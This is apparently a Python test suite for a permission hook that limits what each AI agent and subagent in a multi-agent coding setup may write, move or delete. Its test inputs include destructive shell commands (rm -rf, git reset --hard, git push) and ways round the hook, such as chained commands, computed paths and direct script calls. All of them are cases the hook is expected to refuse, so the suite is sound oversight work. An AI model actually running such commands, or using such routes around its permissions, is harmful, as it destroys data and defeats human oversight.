    edit("v17.4 the page's own agent: the vault's block", VAULT, vp, "release v17.4", "release v99", 2, "ROOT_BLOCK")
    edit("v17.4 and its own text below it", VAULT, vp, "The clock.", "The vault's own note.", 0)
    B("v17.4 a Bash write to a page holding the block", VAULT, "echo x >> %s" % bp, 2, "ROOT_BLOCK")
    B("v17.4 nor for the planner", "planner", "sed -i s/v17.4/v99/ %s" % bp, 2, "ROOT_BLOCK")
    touch(ROOTS + "/readers.md", "# readers\n\nA page from before v17.4: no block yet.\n")
    edit("v17.4 a page with no block yet: as before", VAULT, P(ROOTS + "/readers.md"), "no block yet", "no block", 0)
    write("v17.4 but no block forged onto it", VAULT, P(ROOTS + "/readers.md"), "# readers\n\n" + block, 2, "ROOT_BLOCK")
    write("v17.4 the millwright outside a window: refused", "millwright", mp, page.replace("builders", "millwright"), 2,
          "ROOT_BLOCK")
    set_window({"agent": "millwright", "release": "v17.4", "paths": [mp], "expires_at": time.time() + 3600})
    try:
        write("v17.4 the millwright inside a window that lists its page", "millwright", mp,
              page.replace("builders", "millwright").replace("v17.4", "v17.5"), 0)
        write("v17.4 the vault still not, window or none", VAULT, mp, page.replace("builders", "millwright") + "x\n", 2,
              "ROOT_BLOCK")
    finally:
        set_window(None)


def v17_4_waiting():
    """v17.4 (K3): issues/waiting/ holds the kit defects the millwright diagnosed and reported. The millwright moves a
    letter there from the top of issues, same name, onto nothing, and files its own reports straight there; nobody else
    writes there, the vault included; nothing there is overwritten or edited."""
    m, w = "millwright", "correspondence/issues/waiting"
    os.makedirs(P(w), exist_ok=True)
    touch("correspondence/issues/2026-11-04-builders-the-drain-loops.md", "**From:** builders\n")
    touch("correspondence/issues/2026-11-04-readers-a-fault.md", "**From:** readers\n")
    touch(w + "/2026-11-03-builders-an-old-fault.md", "**From:** builders\n")
    top = P("correspondence/issues/2026-11-04-builders-the-drain-loops.md")
    W("v17.4 the millwright files its own report straight into waiting", m, P(w + "/2026-11-18-millwright-a-fence-gap.md"), 0)
    B("v17.4 the millwright moves a letter there, same name", m, "mv %s %s/" % (top, P(w)), 0)
    B("v17.4 and names it in full", m, "mv %s %s" % (top, P(w + "/2026-11-04-builders-the-drain-loops.md")), 0)
    B("v17.4 never under another name", m, "mv %s %s" % (top, P(w + "/2026-11-04-builders-renamed.md")), 2, "ISSUES_WAITING")
    B("v17.4 never onto a letter there", m, "mv %s %s" % (P("correspondence/issues/2026-11-04-readers-a-fault.md"),
                                                          P(w + "/2026-11-03-builders-an-old-fault.md")), 2, "ISSUES_WAITING")
    touch("correspondence/issues/2026-11-03-builders-an-old-fault.md", "**From:** builders\n")
    B("v17.4 nor into the folder onto a letter there", m, "mv %s %s/" % (
        P("correspondence/issues/2026-11-03-builders-an-old-fault.md"), P(w)), 2, "ISSUES_WAITING")
    W("v17.4 nor over one by the Write tool", m, P(w + "/2026-11-03-builders-an-old-fault.md"), 2, "ISSUES_WAITING")
    expect("v17.4 nor edits one [millwright Edit]", m, "Edit", {"file_path": P(w + "/2026-11-03-builders-an-old-fault.md"),
                                                               "old_string": "builders", "new_string": "x"}, 2, "ISSUES_WAITING")
    B("v17.4 it closes one to handled/", m, "mv %s %s/" % (P(w + "/2026-11-03-builders-an-old-fault.md"),
                                                         P("correspondence/issues/handled")), 0)
    for a in ("builders", VAULT, "planner"):
        W("v17.4 nobody else writes in waiting", a, P(w + "/2026-11-18-%s-x.md" % a), 2, "ISSUES_WAITING")
    W("v17.4 a letter to issues stays at its top", "builders", P("correspondence/issues/2026-11-18-builders-y.md"), 0)


def v17_5_page_delete():
    """The review of #25 (item 2): an agent's delete or move of a page holding the kit's block is refused, and of the
    millwright's page (its CLAUDE.md would import nothing, so it would run with no charter): retiring an agent is the
    owner's command. A page with no block yet is the vault's as before."""
    begin = "<!-- factory: the kit's block. The owner's commands write it; no agent edits these lines. -->"
    end = "<!-- factory: end of the kit's block -->"
    page = "# builders\n\n## This factory\n\n%s\n| **Kit** | `kit`, release v17.4 |\n%s\n\n## Own\n\nThe clock.\n" % (begin, end)
    for stem in ("builders", "millwright"):
        touch(ROOTS + "/%s.md" % stem, page.replace("builders", stem))
    touch(ROOTS + "/readers.md", "# readers\n\nA page from before v17.4: no block yet.\n")
    bp, mp, rp = P(ROOTS + "/builders.md"), P(ROOTS + "/millwright.md"), P(ROOTS + "/readers.md")
    os.makedirs(P(VAULT_DIR + "/attic"), exist_ok=True)
    for a in (VAULT, "planner"):
        B("v17.5 rm of a page holding the block", a, "rm %s" % bp, 2, "ROOT_BLOCK")
        B("v17.5 nor a move away", a, "mv %s %s" % (bp, P(VAULT_DIR + "/attic/builders.md")), 2, "ROOT_BLOCK")
        B("v17.5 nor git rm", a, "git -C %s rm -q %s" % (P(VAULT_DIR), bp), 2, "ROOT_BLOCK")
        B("v17.5 nor the millwright's page", a, "rm -f %s" % mp, 2, "ROOT_BLOCK")
        B("v17.5 nor its folder whole", a, "rm -rf %s" % P(ROOTS), 2, "ROOT_BLOCK")
    B("v17.5 the millwright neither, its own page", "millwright", "rm %s" % mp, 2, "ROOT_BLOCK")
    B("v17.5 a page with no block yet: the vault's, as before", VAULT, "mv %s %s" % (rp, P(VAULT_DIR + "/attic/readers.md")), 0)


def v17_5_no_exception():
    """v17.5 (K1, the owner's decision of 11-15): the planner writes no other agent's settings, page or rules. Its
    writes are judged as any agent's: another agent's settings.json and settings.local.json (FENCE_FILES), another
    agent's page and a CLAUDE.md in another agent's repository (OUT_OF_LANE), each by the Write tool, the Edit tool and
    a Bash redirect. The refusal says where the change goes instead. Its own lanes, the vault's page writes outside the
    kit's block and the millwright's rules upkeep are unchanged."""
    o = "planner"
    touch(ROOTS + "/inspector.md", "# inspector\n\nThe vault's text.\n")
    for a, repo in AGENTS.items():
        if a in (o, VAULT):
            continue
        for name in ("settings.json", "settings.local.json"):
            touch(repo + "/.claude/" + name, "{}\n")
            path = P(repo + "/.claude/" + name)
            W("v17.5 another agent's %s" % name, o, path, 2, "FENCE_FILES")
            expect("v17.5 another agent's %s [planner Edit]" % name, o, "Edit",
                   {"file_path": path, "old_string": "{}", "new_string": "{\"model\": \"x\"}"}, 2, "FENCE_FILES")
            B("v17.5 another agent's %s" % name, o, "echo {} > %s" % path, 2, "FENCE_FILES")
        touch(repo + "/CLAUDE.md", "@roots/%s.md\n\nA rule.\n" % a)
        md = P(repo + "/CLAUDE.md")
        W("v17.5 a CLAUDE.md in another agent's repository", o, md, 2, "OUT_OF_LANE")
        expect("v17.5 a CLAUDE.md in another agent's repository [planner Edit]", o, "Edit",
               {"file_path": md, "old_string": "A rule.", "new_string": "Another."}, 2, "OUT_OF_LANE")
        B("v17.5 a CLAUDE.md in another agent's repository", o, "echo x >> %s" % md, 2, "OUT_OF_LANE")
    page = P(ROOTS + "/inspector.md")
    W("v17.5 another agent's page", o, page, 2, "OUT_OF_LANE")
    expect("v17.5 another agent's page [planner Edit]", o, "Edit",
           {"file_path": page, "old_string": "The vault's text.", "new_string": "Mine."}, 2, "OUT_OF_LANE")
    B("v17.5 another agent's page", o, "echo x >> %s" % page, 2, "OUT_OF_LANE")
    # the refusal says where the change goes
    def says(name, path, words):
        got, err = drive(o, {"tool_name": "Write", "tool_input": {"file_path": path, "content": "x"}, "cwd": ROOT,
                             "scratchpad_dir": SCRATCH})
        record(name + " [planner Write]", got == 2 and all(w in err for w in words), "exit %s; %s" % (got, err))
    says("v17.5 a setting goes to the vault, for factory.toml", P("readers/.claude/settings.json"),
         ["a vault update", "factory.toml", "factory apply settings"])
    says("v17.5 a page goes to the vault", page, ["a vault update"])
    says("v17.5 a stale rule goes to issues", P("readers/CLAUDE.md"), ["a rules edit", "issues"])
    # unchanged: its own lanes, the vault's page writes, the millwright's rules upkeep
    W("v17.5 its own repository", o, P("planner/notes.md"), 0)
    W("v17.5 its own mailbox", o, P("correspondence/planner/x.md"), 0)   # #35's third review: handled/ by a move only
    W("v17.5 a work order into a room's mailbox", o, P("correspondence/readers/2026-11-18-planner-t2-work.md"), 0)
    W("v17.5 its own CLAUDE.md still refused", o, P("planner/CLAUDE.md"), 2, "OWN_ROOT")
    W("v17.5 its own page still refused", o, P(ROOTS + "/planner.md"), 2, "OWN_ROOT")
    W("v17.5 the vault writes another agent's page, outside the block, as before", VAULT, page, 0)
    os.makedirs(P("builders/.git"), exist_ok=True)              # a crew repository: the upkeep lane's
    touch("builders/CLAUDE.md", "@%s/builders.md\n\nA rule.\n" % P(ROOTS))
    expect("v17.5 the millwright's rules edit, as before [millwright Edit]", "millwright", "Edit",
           {"file_path": P("builders/CLAUDE.md"), "old_string": "A rule.", "new_string": "A rule, re-pointed."}, 0)



def v17_6_subagents():
    """v17.6 (K1, K2): the read-only subagents write nothing: the scout (a room's, the inspector's) and the vault's
    reader and second reader, named by the hook input's agent_type. No Write or Edit, no Bash command that writes; a
    search and a test run are theirs. Any other subagent is held as its parent; since v18.3, a subagent of the vault
    the fence does not name writes nothing."""
    sub = dict(agent_id="sa1")
    for parent, kind, path in (("builders", "scout", P("builders/notes.md")), ("inspector", "scout", P("inspector/x.md")),
                               (VAULT, "reader", P(VAULT_DIR + "/Spec/a.md")), (VAULT, "second-reader", P(VAULT_DIR + "/Spec/b.md"))):
        W("v17.6 a %s writes nothing" % kind, parent, path, 2, "SUBAGENT_WRITES", agent_type=kind, **sub)
        expect("v17.6 nor edits [%s %s Edit]" % (parent, kind), parent, "Edit",
               {"file_path": path, "old_string": "a", "new_string": "b"}, 2, "SUBAGENT_WRITES", agent_type=kind, **sub)
        B("v17.6 nor writes by Bash (%s)" % kind, parent, "echo x > %s" % path, 2, "SUBAGENT_WRITES", agent_type=kind, **sub)
        B("v17.6 a search is its own (%s)" % kind, parent, "grep -rn needle %s" % os.path.dirname(path), 0, agent_type=kind, **sub)
    B("v2.0.0 the scout reads what is to be sorted", "builders", "factory board sort", 0, agent_type="scout", **sub)
    B("v2.0.0 a code-scout of the planner sorts nothing", "planner", "factory board sort clock-t2 --close built", 2, "SUBAGENT_WRITES", agent_type="code-scout", **sub)
    B("v17.6 the scout runs the suite", "builders", "python3 -m pytest -q", 0, agent_type="scout", cwd=P("builders"), **sub)
    W("v17.6 the test-maker still writes its tests", "builders", P("builders/tests/test_x.py"), 0, agent_type="test-maker", **sub)
    # v18.3 (K2): a subagent of the vault the fence does not name writes nothing (it was held as the vault until v18.3)
    W("v17.6 the vault's unnamed subagent writes no page (v18.3)", VAULT, P(VAULT_DIR + "/Spec/c.md"), 2, "WORKER_LANE", **sub)
    W("v17.6 nor a component repository", VAULT, P("builders/x.md"), 2, "WORKER_LANE", **sub)


def v18_3_workers():
    """v18.3 (K2): under the vault, the hook input's agent_type decides what a subagent may write. The scribe: the
    vault's pages, by Write and Edit, where the vault may write; its shell is the check and the commit of the vault's
    own repository; never the mail folder, never a task note's kit-owned parts. The mail clerk: a new letter signed as
    the vault, and a letter's move from the vault's mailbox to its handled/; never a page, never an edit of a letter,
    never the owner's mailbox. Any other subagent of the vault: nothing. A room's subagents keep their crew's lanes."""
    sub = dict(agent_id="sa2")
    v = VAULT_DIR
    page = P(v + "/Spec/worker-page.md")
    touch(v + "/Spec/worker-page.md", "# A page\n\nIts text.\n")
    V18_2_TASK = V14_TASK.replace("state: %(state)s\n", "state: %(state)s\norders: [%(orders)s]\nholds: []\n")
    tn = v + "/Board/Tasks/p1-bell1/p1-t1207-builders.md"
    touch(tn, V18_2_TASK % {"t": "p1-t1207-builders", "g": "p1-bell1", "block": "bell-rings", "state": "claimed", "what": "rings",
                             "orders": "wo7"})
    scribe = dict(agent_type="scribe", **sub)
    W("v18.3 the scribe writes a vault page", VAULT, page, 0, **scribe)
    expect("v18.3 and edits one [vault scribe Edit]", VAULT, "Edit",
           {"file_path": page, "old_string": "Its text.", "new_string": "Its text, laid out."}, 0, **scribe)
    W("v18.3 the scribe never writes in the mail folder", VAULT,
      P("correspondence/planner/2027-01-15-vault-t2-a-ruling.md"), 2, "WORKER_LANE", **scribe)
    expect("v18.3 nor a task note's kit-owned part [vault scribe Edit]", VAULT, "Edit",
           {"file_path": P(tn), "old_string": "state: claimed", "new_string": "state: done"}, 2, "TASK_NOTE", **scribe)
    B("v18.3 the scribe runs the check", VAULT, "factory check vault Spec/worker-page.md", 0, cwd=P(v), **scribe)
    B("v18.3 and commits the vault's repository", VAULT, 'git -C %s commit -m "lay out" -- Spec/worker-page.md' % P(v), 0,
      cwd=P(v), **scribe)
    B("v18.3 no other command that writes: a copy", VAULT, "cp %s %s" % (page, P(v + "/Spec/copy.md")), 2, "WORKER_LANE",
      cwd=P(v), **scribe)
    B("v18.3 nor a checkout", VAULT, "git -C %s checkout -- Spec/worker-page.md" % P(v), 2, "WORKER_LANE", cwd=P(v), **scribe)
    B("v18.3 nor another factory command", VAULT, "factory poke planner hello", 2, "WORKER_LANE", cwd=P(v), **scribe)
    clerk = dict(agent_type="mail-clerk", **sub)
    W("v18.3 the mail clerk places a letter signed as the vault", VAULT,
      P("correspondence/planner/2027-01-15-vault-t2-a-ruling.md"), 0, **clerk)
    W("v18.3 under the vault's own letter rules", VAULT,
      P("correspondence/planner/2027-01-15-inspector-t2-tests-accepted.md"), 2, "LETTER_SENDER", **clerk)
    W("v18.3 never a page", VAULT, page, 2, "WORKER_LANE", **clerk)
    W("v18.3 never the owner's mailbox", VAULT, P("correspondence/%s/2027-01-15-vault-t2-a-note.md" % OWNER_BOX), 2,
      "WORKER_LANE", **clerk)
    touch("correspondence/vault/2027-01-15-builders-t2-a-question.md", "**From:** builders\n")
    expect("v18.3 never an edit of a letter [vault mail-clerk Edit]", VAULT, "Edit",
           {"file_path": P("correspondence/vault/2027-01-15-builders-t2-a-question.md"), "old_string": "builders",
            "new_string": "x"}, 2, "WORKER_LANE", **clerk)
    B("v18.3 the clerk files a letter to the vault's handled/", VAULT, "mv %s %s" % (
        P("correspondence/vault/2027-01-15-builders-t2-a-question.md"), P("correspondence/vault/handled/")), 0, **clerk)
    touch("correspondence/planner/2027-01-15-builders-t2-for-the-planner.md", "x")
    B("v18.3 but never another mailbox's", VAULT, "mv %s %s" % (
        P("correspondence/planner/2027-01-15-builders-t2-for-the-planner.md"),
        P("correspondence/planner/handled/")), 2, "WORKER_LANE", **clerk)
    B("v18.3 nor a shell write", VAULT, "echo x > %s" % P("correspondence/vault/handled/x.md"), 2, "WORKER_LANE", **clerk)
    for kind in ("a-helper", None):
        named = dict(agent_type=kind, **sub) if kind else sub
        W("v18.3 any other subagent of the vault writes nothing (%s)" % (kind or "unnamed"), VAULT, page, 2, "WORKER_LANE",
          **named)
        B("v18.3 nor by Bash (%s)" % (kind or "unnamed"), VAULT, "echo x > %s" % page, 2, "WORKER_LANE", **named)
    W("v18.3 a room's subagent keeps its crew's lanes", "builders", P("builders/src/x.py"), 0,
      agent_type="implementation", **sub)


def v17_6_skills():
    """v17.6 (K3): no agent writes a skill (.claude/skills/), as no agent writes a subagent definition; the millwright
    installs one inside an update window that lists it."""
    sk = P("builders/.claude/skills/tests-stage/SKILL.md")
    for a in ("builders", VAULT, "planner", "inspector"):
        W("v17.6 a skill is the kit's", a, sk, 2, "FENCE_FILES")
    B("v17.6 nor by Bash", "builders", "echo x > %s" % sk, 2, "FENCE_FILES")
    W("v17.6 the vault's own skill neither", VAULT, P(VAULT_DIR + "/.claude/skills/gap-hunt/SKILL.md"), 2, "FENCE_FILES")
    set_window({"agent": "millwright", "release": "v17.6", "paths": [sk], "expires_at": time.time() + 3600})
    try:
        W("v17.6 the millwright inside a window that lists it", "millwright", sk, 0)
    finally:
        set_window(None)

def review_27_harmless():
    """The review of #27, item 1: a read-only subagent's command that writes only to /dev/null, /dev/stdout or
    /dev/stderr writes nothing; it is allowed, as the main judge allows it (HARMLESS). A write to a file stays refused."""
    sub = dict(agent_id="sa1")
    for parent, kind, cwd in (("builders", "scout", P("builders")), (VAULT, "reader", P(VAULT_DIR)),
                              (VAULT, "second-reader", P(VAULT_DIR))):
        for cmd in ("grep -rn needle . 2>/dev/null", "python3 -m pytest -q > /dev/null 2>&1", "ls > /dev/null",
                    "cat a.py | tee /dev/null"):
            B("review #27 a write to nowhere is no write (%s: %s)" % (kind, cmd), parent, cmd, 0, agent_type=kind, cwd=cwd, **sub)
        B("review #27 a file is still a write (%s)" % kind, parent, "echo x > notes.md", 2, "SUBAGENT_WRITES",
          agent_type=kind, cwd=cwd, **sub)


def v17_7_generated():
    """v17.7 (K4): an installed generated file is closed to every agent: an edit, an overwrite, a move and a delete are
    refused by Write, Edit and Bash alike; the one way to replace it is `factory table install`. The fence knows one by
    the kit's record (<tools_dir>/fleet/generated-files.jsonl) and fails closed when it cannot read it."""
    gen, plain = "builders/src/names.json", "builders/src/plain.json"
    touch(gen, '{"table": []}\n')
    touch(plain, "{}\n")
    touch("builders/src/app.py")
    pkg = "correspondence/builders/2026-11-20-planner-t3-names/names.json"
    touch(pkg, '{"table": []}\n')
    rec = P("_tools/fleet/generated-files.jsonl")
    os.makedirs(os.path.dirname(rec), exist_ok=True)
    row = {"at": "2026-11-20T10:00:00Z", "repository": P("builders"), "path": P(gen), "file": "names.json",
           "source_page": "The Tick Clock", "source_version": "a" * 40, "source_digest": "b" * 64}
    with open(rec, "w") as h:
        h.write(json.dumps(row) + "\n")
    try:
        for tool in ("Write", "Edit", "MultiEdit"):
            W("v17.7 an installed generated file is closed", "builders", P(gen), 2, "GENERATED", tool=tool)
        for a in ("planner", "inspector", VAULT):
            W("v17.7 to every agent", a, P(gen), 2, None)
        B("v17.7 by a redirect", "builders", "echo '{}' > %s" % P(gen), 2, "GENERATED")
        B("v17.7 by sed -i", "builders", "sed -i 's/a/b/' %s" % P(gen), 2, "GENERATED")
        B("v17.7 by mv away", "builders", "mv %s %s" % (P(gen), P("builders/src/old.json")), 2, "GENERATED")
        B("v17.7 by mv over it", "builders", "mv %s %s" % (P(plain), P(gen)), 2, "GENERATED")
        B("v17.7 by cp over it", "builders", "cp %s %s" % (P(plain), P(gen)), 2, "GENERATED")
        B("v17.7 by rm", "builders", "rm %s" % P(gen), 2, "GENERATED")
        B("v17.7 by rm -r of its folder", "builders", "rm -r %s" % P("builders/src"), 2, "GENERATED")
        B("v17.7 by moving its folder", "builders", "mv %s %s" % (P("builders/src"), P("builders/old")), 2, "GENERATED")
        W("v17.7 an ordinary .json beside it stays the room's", "builders", P(plain), 0)
        B("v17.7 the one way to replace it: factory table install", "builders",
          "factory table install %s %s" % (P(pkg), P(gen)), 0)
        B("v17.7 a first install, in its own repository", "builders",
          "factory table install %s %s" % (P(pkg), P("builders/src/more.json")), 0)
        B("v17.7 an install outside the caller's lanes", "builders",
          "factory table install %s %s" % (P(pkg), P("store/names.json")), 2, "OUT_OF_LANE")
        B("v17.7 an install whose destination is computed", "builders",
          "factory table install %s $DEST" % P(pkg), 2, "UNRESOLVED")
        B("v17.7 install is no way around it for another file", "builders",
          "factory table install %s %s && rm %s" % (P(pkg), P("builders/src/more.json"), P(gen)), 2, "GENERATED")
        with open(rec, "a") as h:
            h.write("not json\n")
        W("v17.7 the record unreadable: a .json write is refused", "builders", P(plain), 2, "GENERATED")
        B("v17.7 as is a folder's delete", "builders", "rm -r %s" % P("builders/src"), 2, "GENERATED")
        W("v17.7 a write that cannot be a generated file goes on", "builders", P("builders/src/app.py"), 0)
    finally:
        os.remove(rec)
    W("v17.7 with no record, a .json is any file", "builders", P(gen), 0)


def v19_3_planner():
    """v19.3 (K10, K5): a table of type `orchestrator` is read as retired: the fence knows no such agent and refuses its
    every write, failing closed. The planner's six subagents only read and return what they found: none writes, and a
    search is theirs."""
    retired = os.path.join(SB, "retired.toml")
    with open(retired, "w") as h:
        h.write(config_text() + '\n[agents.conductor]\ntype = "orchestrator"\ndir = "conductor"\n')
    os.makedirs(P("conductor"), exist_ok=True)
    W("v19.3 a retired orchestrator writes nothing, even its own repository", "conductor", P("conductor/notes.md"), 2,
      "FAIL_CLOSED", config=retired)
    B("v19.3 nor runs a board command", "conductor", "factory board add order p1-t1207-builders builders", 2, "FAIL_CLOSED",
      config=retired)
    W("v19.3 the planner beside it writes its own mailbox", "planner", P("correspondence/planner/2027-01-15-planner-x.md"),
      0, config=retired)
    sub = dict(agent_id="sa1")
    for kind in ("spec-reader", "second-reader", "diff-reader", "task-drafter", "code-scout", "order-writer"):
        W("v19.3 the planner's %s writes nothing" % kind, "planner", P("planner/notes.md"), 2, "SUBAGENT_WRITES",
          agent_type=kind, **sub)
        B("v19.3 nor runs a board command (%s)" % kind, "planner", "factory board add order p1-t1207-builders builders", 2,
          "SUBAGENT_WRITES", agent_type=kind, **sub)
        B("v19.3 a search is its own (%s)" % kind, "planner", "grep -rn needle %s" % P("builders"), 0, agent_type=kind,
          **sub)
    B("v19.3 the planner itself adds an order", "planner", "factory board add order p1-t1207-builders builders", 0)


def review_45_planner():
    """The review of #45 (planner 7, 12). A retired orchestrator's mailbox is an old name: nothing reads it, so a new
    letter there is refused by every agent, naming the vault's mailbox. A read-only subagent that runs the kit's own
    scripts (`python3 <kit>/bin/factorycli.py board add goal ...`) is refused as `factory` is; reading the unplanned
    board is anyone's, and the vault's reader may still run `factory check vault`."""
    retired = os.path.join(SB, "retired45.toml")
    with open(retired, "w") as h:
        h.write(config_text() + '\n[agents.conductor]\ntype = "orchestrator"\ndir = "conductor"\n')
    os.makedirs(P("correspondence/conductor"), exist_ok=True)
    for a in ("builders", "planner", "inspector", VAULT):
        W("review 45: a letter to the retired orchestrator's mailbox is refused", a,
          P("correspondence/conductor/2027-01-15-%s-x.md" % a), 2, "MAILBOX_OLD_NAME", config=retired)
    kit = os.path.dirname(KIT_HOOKS)
    sub = dict(agent_id="sa1")
    for kind in ("code-scout", "spec-reader"):
        for cmd in ("python3 %s/bin/factorycli.py board add goal p1-clock9 x" % kit,
                    "python3 %s/bin/board.py add goal p1-clock9 x" % kit,
                    "/usr/bin/python3 %s/bin/factorycli.py board idle planner" % kit,
                    "cd %s/bin && python3 factorycli.py board add goal p1-clock9 x" % kit,
                    "%s/bin/factorycli.py board add goal p1-clock9 x" % kit):
            B("review 45: a read-only subagent runs no kit script (%s): %s" % (kind, cmd[:40]), "planner", cmd, 2,
              "SUBAGENT_WRITES", agent_type=kind, **sub)
        B("review 45: the unplanned board is anyone's read (%s)" % kind, "planner", "factory board unplanned", 0,
          agent_type=kind, **sub)
    B("review 45: the vault's reader runs factory check vault", VAULT, "factory check vault", 0, agent_type="reader",
      **sub)


def v19_4_verdict_hint():
    """v19.4 (K3): a letter carrying a verdict is refused, and the board command it names is K3's: a denial names the
    requirement that failed."""
    text = ("**From:** inspector\n**To:** planner\n**Date:** 2026-11-30\n**Subject:** s\n"
            "**Asking for:** awareness, no action\n**Task:** p1-t2-builders\n**Verdict:** denied\n")
    got, err = drive("inspector", {"tool_name": "Write", "cwd": ROOT, "scratchpad_dir": SCRATCH, "tool_input": {
        "file_path": P("correspondence/planner/2026-11-30-inspector-t2-note.md"), "content": text}})
    record("v19.4 a verdict letter names `rule <wo> deny --failed`", got == 2 and "deny --failed <requirement>" in err,
           "exit %s; %s" % (got, err))


def v19_4_housekeeper():
    """v19.4 (K5): a room's housekeeper writes inside the repository of its room's open run (`factory housekeep
    start`), before the run's deadline, never a test or a file that sets behaviour by its path, deletes nothing, and
    never commits or changes history; with no run open, or past its time, it writes nothing. The log-reader writes
    nothing."""
    import json as _json
    sub = dict(agent_id="sa9")
    hk = dict(agent_type="housekeeper", **sub)
    record_rel = "_tools/housekeeping/runs.json"

    def run(deadline, room="builders", outcome="open"):
        touch(record_rel, _json.dumps({P("builders/alpha"): {"room": room, "outcome": outcome, "deadline": deadline,
                                                             "started": time.time() - 60}}))
    touch("builders/alpha/README.md", "# a\n")
    touch("builders/alpha/old.md", "old\n")
    touch("builders/beta/README.md", "# b\n")
    run(time.time() + 3600)
    W("v19.4 the housekeeper tidies its run's repository", "builders", P("builders/alpha/README.md"), 0, **hk)
    expect("v19.4 and edits there [builders housekeeper Edit]", "builders", "Edit",
           {"file_path": P("builders/alpha/README.md"), "old_string": "a", "new_string": "A"}, 0, **hk)
    B("v19.4 a formatter's redirect there", "builders", "echo x > %s" % P("builders/alpha/notes.md"), 0, **hk)
    B("v19.4 it reads git", "builders", "git -C %s status --porcelain" % P("builders/alpha"), 0, **hk)
    B("v19.4 and the board", "builders", "factory board jobs builders", 0, **hk)
    for rel in ("builders/alpha/tests/test_app.py", "builders/alpha/test_app.py", "builders/alpha/app.spec.js",
                "builders/alpha/requirements.txt", "builders/alpha/package.json", "builders/alpha/.github/workflows/ci.yml"):
        W("v19.4 never a test or what sets behaviour: %s" % rel, "builders", P(rel), 2, "HOUSEKEEPER", **hk)
    B("v19.4 nor by Bash", "builders", "echo x >> %s" % P("builders/alpha/tests/test_app.py"), 2, "HOUSEKEEPER", **hk)
    W("v19.4 never another repository of its room's", "builders", P("builders/beta/README.md"), 2, "HOUSEKEEPER", **hk)
    W("v19.4 nor its room's other folder", "builders", P("site/notes.md"), 2, "HOUSEKEEPER", **hk)
    B("v19.4 it deletes nothing", "builders", "rm %s" % P("builders/alpha/old.md"), 2, "HOUSEKEEPER", **hk)
    for cmd in ("git -C %s commit -am tidy" % P("builders/alpha"), "git -C %s push" % P("builders/alpha"),
                "git -C %s reset --hard" % P("builders/alpha"), "git -C %s stash" % P("builders/alpha"),
                "git -C %s checkout -- README.md" % P("builders/alpha")):
        B("v19.4 it never commits or changes history: %s" % cmd.split()[3], "builders", cmd, 2, "HOUSEKEEPER", **hk)
    B("v19.4 it runs no factory command that writes", "builders", "factory housekeep done", 2, "HOUSEKEEPER", **hk)
    run(time.time() - 1)
    W("v19.4 past its time it writes nothing", "builders", P("builders/alpha/README.md"), 2, "HOUSEKEEPER", **hk)
    run(time.time() + 3600, outcome="returned")
    W("v19.4 with no run open it writes nothing", "builders", P("builders/alpha/README.md"), 2, "HOUSEKEEPER", **hk)
    run(time.time() + 3600, room="readers")
    W("v19.4 nor in another room's run", "builders", P("builders/alpha/README.md"), 2, "HOUSEKEEPER", **hk)
    touch(record_rel, "{not json")
    W("v19.4 a record it cannot read: refused", "builders", P("builders/alpha/README.md"), 2, "HOUSEKEEPER", **hk)
    os.remove(P(record_rel))
    W("v19.4 no record at all: refused", "builders", P("builders/alpha/README.md"), 2, "HOUSEKEEPER", **hk)
    W("v19.4 the room itself is not held to it", "builders", P("builders/alpha/README.md"), 0)
    W("v19.4 the log-reader writes nothing", "builders", P("builders/alpha/notes.md"), 2, "SUBAGENT_WRITES",
      agent_type="log-reader", **sub)
    B("v19.4 nor by Bash (log-reader)", "builders", "echo x > %s" % P("builders/alpha/notes.md"), 2, "SUBAGENT_WRITES",
      agent_type="log-reader", **sub)
    B("v19.4 it reads a log", "builders", "grep -n FAIL %s" % P("builders/alpha/README.md"), 0, agent_type="log-reader",
      **sub)


def review_46_housekeeper():
    """The review of #46 (finding 5): a housekeeper's Bash is held to its run's time too. A formatter or linter writes
    files the fence cannot name, so past the run's deadline, with its run stopped or with no run, the housekeeper runs
    only git and factory to read; within its run the formatter runs as before."""
    import json as _json
    hk = dict(agent_id="sa9", agent_type="housekeeper")
    record_rel = "_tools/housekeeping/runs.json"
    alpha = P("builders/alpha")

    def run(deadline, outcome="open"):
        touch(record_rel, _json.dumps({alpha: {"room": "builders", "outcome": outcome, "deadline": deadline,
                                               "started": time.time() - 3600}}))
    touch("builders/alpha/README.md", "# a\n")
    run(time.time() + 3600)
    expect("review 46 within its run a formatter runs [builders housekeeper Bash]", "builders", "Bash",
           {"command": "black ."}, 0, cwd=alpha, **hk)
    for label, setup in (("past its time", lambda: run(time.time() - 60)),
                         ("its run stopped", lambda: run(time.time() + 600, outcome="stopped")),
                         ("no record", lambda: os.path.exists(P(record_rel)) and os.remove(P(record_rel)))):
        setup()
        for cmd in ("black .", "ruff check --fix .", "npx prettier --write ."):
            expect("review 46 %s: %s refused [builders housekeeper Bash]" % (label, cmd.split()[0]), "builders",
                   "Bash", {"command": cmd}, 2, "HOUSEKEEPER", cwd=alpha, **hk)
        expect("review 46 %s: git to read still runs [builders housekeeper Bash]" % label, "builders", "Bash",
               {"command": "git -C %s diff --stat" % alpha}, 0, cwd=alpha, **hk)
        expect("review 46 %s: and the board [builders housekeeper Bash]" % label, "builders", "Bash",
               {"command": "factory board jobs builders"}, 0, cwd=alpha, **hk)
    expect("review 46 the room itself is not held to it [builders Bash]", "builders", "Bash", {"command": "black ."}, 0,
           cwd=alpha)


def review_46_inspector_subagents():
    """The review of #46 (finding 3): the inspector's three subagents return findings, never a ruling. Named in the hook
    input's agent_type, none runs a `factory` command but a read, commits, or writes outside the system temp folder and
    the scratchpad, where its throwaway copies are; the inspector's own session is unchanged."""
    conf = VAULT_DIR + "/Conformance"
    shop = P("builders/alpha")
    copy = os.path.join(TMP, "copy-1")
    for sub in ("test-runner", "code-checker", "test-inspector", "order-inspector", "phase-checker"):   # v22.2, v22.3: the last two
        a = dict(agent_id="sa1", agent_type=sub)
        for cmd in ("factory board rule wo%d confirm" % 7, "factory board rule wo%d --answer %s" % (7, copy), "factory board rule wo%d deny --failed t2-r1 no" % 7,
                    "factory board checked wo%d %s" % (7, "a" * 40), "factory board stuck wo%d --why x" % 7):
            B("review 46 %s never rules: %s" % (sub, " ".join(cmd.split()[1:3])), "inspector", cmd, 2,
              "INSPECTOR_SUBAGENT", **a)
        B("review 46 %s reads the board" % sub, "inspector", "factory board show wo%d" % 7, 0, **a)
        W("review 46 %s writes no conformance note" % sub, "inspector", P(conf + "/p1-t2-builders.md"), 2, "INSPECTOR_SUBAGENT",
          **a)
        B("review 46 %s nor by bash" % sub, "inspector", "echo x > %s" % P(conf + "/p1-t3-builders.md"), 2, "INSPECTOR_SUBAGENT",
          **a)
